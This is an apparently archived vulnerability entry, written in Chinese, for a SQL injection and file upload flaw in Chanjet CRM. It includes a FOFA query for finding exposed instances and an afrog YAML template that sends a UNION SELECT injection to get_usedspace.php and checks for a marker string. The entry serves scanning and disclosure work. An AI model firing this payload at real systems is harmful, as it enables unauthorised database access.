---
title: 'chanjet-crm-get-usedspace-sql-injection: 畅捷CRM SQL注入+后台文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: chanjet-crm
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/chanjet-crm-get-usedspace-sql-injection.yaml
biupoc_url: https://poc.biu.life/ti/whgTfQ44wYoaxQ2ZVaSK-lZM-xOBYtbuyeQrsUexKfocWEUXIXICiSRJ1PETrMICTVR6pWZjtQBIeuGqoIA0hgP8u0Ysknj2TXJfOODzD4xov5iF3kKSKQVkboQsAiGr7GLBYbyU0lE5bIWjbT8
references:
- https://zhuanlan.zhihu.com/p/17347588314
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%95%85%E6%8D%B7CRM-get_usedspace.php-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17775830.html
- https://blog.csdn.net/qq_34780861/article/details/137641596
- https://cn-sec.com/archives/1349370.html
- https://www.saury.net/2250.html
- https://zhuanlan.zhihu.com/p/623806778
- https://developer.aliyun.com/article/1337151
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/chanjet-CRM-sqli.yaml
- https://www.knowsafe.com/ti/info/0/1003447
---

# chanjet-crm-get-usedspace-sql-injection: 畅捷CRM SQL注入+后台文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/whgTfQ44wYoaxQ2ZVaSK-lZM-xOBYtbuyeQrsUexKfocWEUXIXICiSRJ1PETrMICTVR6pWZjtQBIeuGqoIA0hgP8u0Ysknj2TXJfOODzD4xov5iF3kKSKQVkboQsAiGr7GLBYbyU0lE5bIWjbT8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：chanjet-crm
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

畅捷CRM是面向小企业全力打造的简单、实用的客户关系管理应用!畅捷CRM帮助企业用好自己的客户资源、管好商机跟进过程、引导好业务员跟单行为。畅捷CRM系统存在SQL注入和后台文件上传漏洞，攻击者可以通过上传木马执行任意命令，获取服务器管理权限。fofa: title="畅捷CRM"

## PoC

```yaml
id: chanjet-crm-get-usedspace-sql-injection

info:
  name: 畅捷CRM SQL注入+后台文件上传漏洞
  author: daffainfo
  severity: high
  verified: true
  description: |-
    畅捷CRM是面向小企业全力打造的简单、实用的客户关系管理应用!畅捷CRM帮助企业用好自己的客户资源、管好商机跟进过程、引导好业务员跟单行为。畅捷CRM系统存在SQL注入和后台文件上传漏洞，攻击者可以通过上传木马执行任意命令，获取服务器管理权限。
    fofa: title="畅捷CRM"
  reference:
    - https://mp.weixin.qq.com/s/ZjjXqN1RDeOQIH9ueTPymQ
  tags: chanjet-crm,sqli
  created: 2025/08/29

rules:
  r0:
    request:
      method: GET
      path: /webservice/get_usedspace.php?site_id=-1159 UNION ALL SELECT CONCAT(0x6f6c6436,0x6f6c6436,0x6f6c6436)--
    expression: response.status == 200 && response.body.bcontains(b'old6old6old6')
expression: r0()
```

独立文件：[`pocs/2025/2025_chanjet-crm-get-usedspace-sql-injection-畅捷crm-sql注入-后台文件上传漏洞.yaml`](../../pocs/2025/2025_chanjet-crm-get-usedspace-sql-injection-畅捷crm-sql注入-后台文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/chanjet-crm-get-usedspace-sql-injection.yaml
- https://zhuanlan.zhihu.com/p/17347588314
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%95%85%E6%8D%B7CRM-get_usedspace.php-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17775830.html
- https://blog.csdn.net/qq_34780861/article/details/137641596
- https://cn-sec.com/archives/1349370.html
- https://www.saury.net/2250.html
- https://zhuanlan.zhihu.com/p/623806778
- https://developer.aliyun.com/article/1337151
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/chanjet-CRM-sqli.yaml
- https://www.knowsafe.com/ti/info/0/1003447
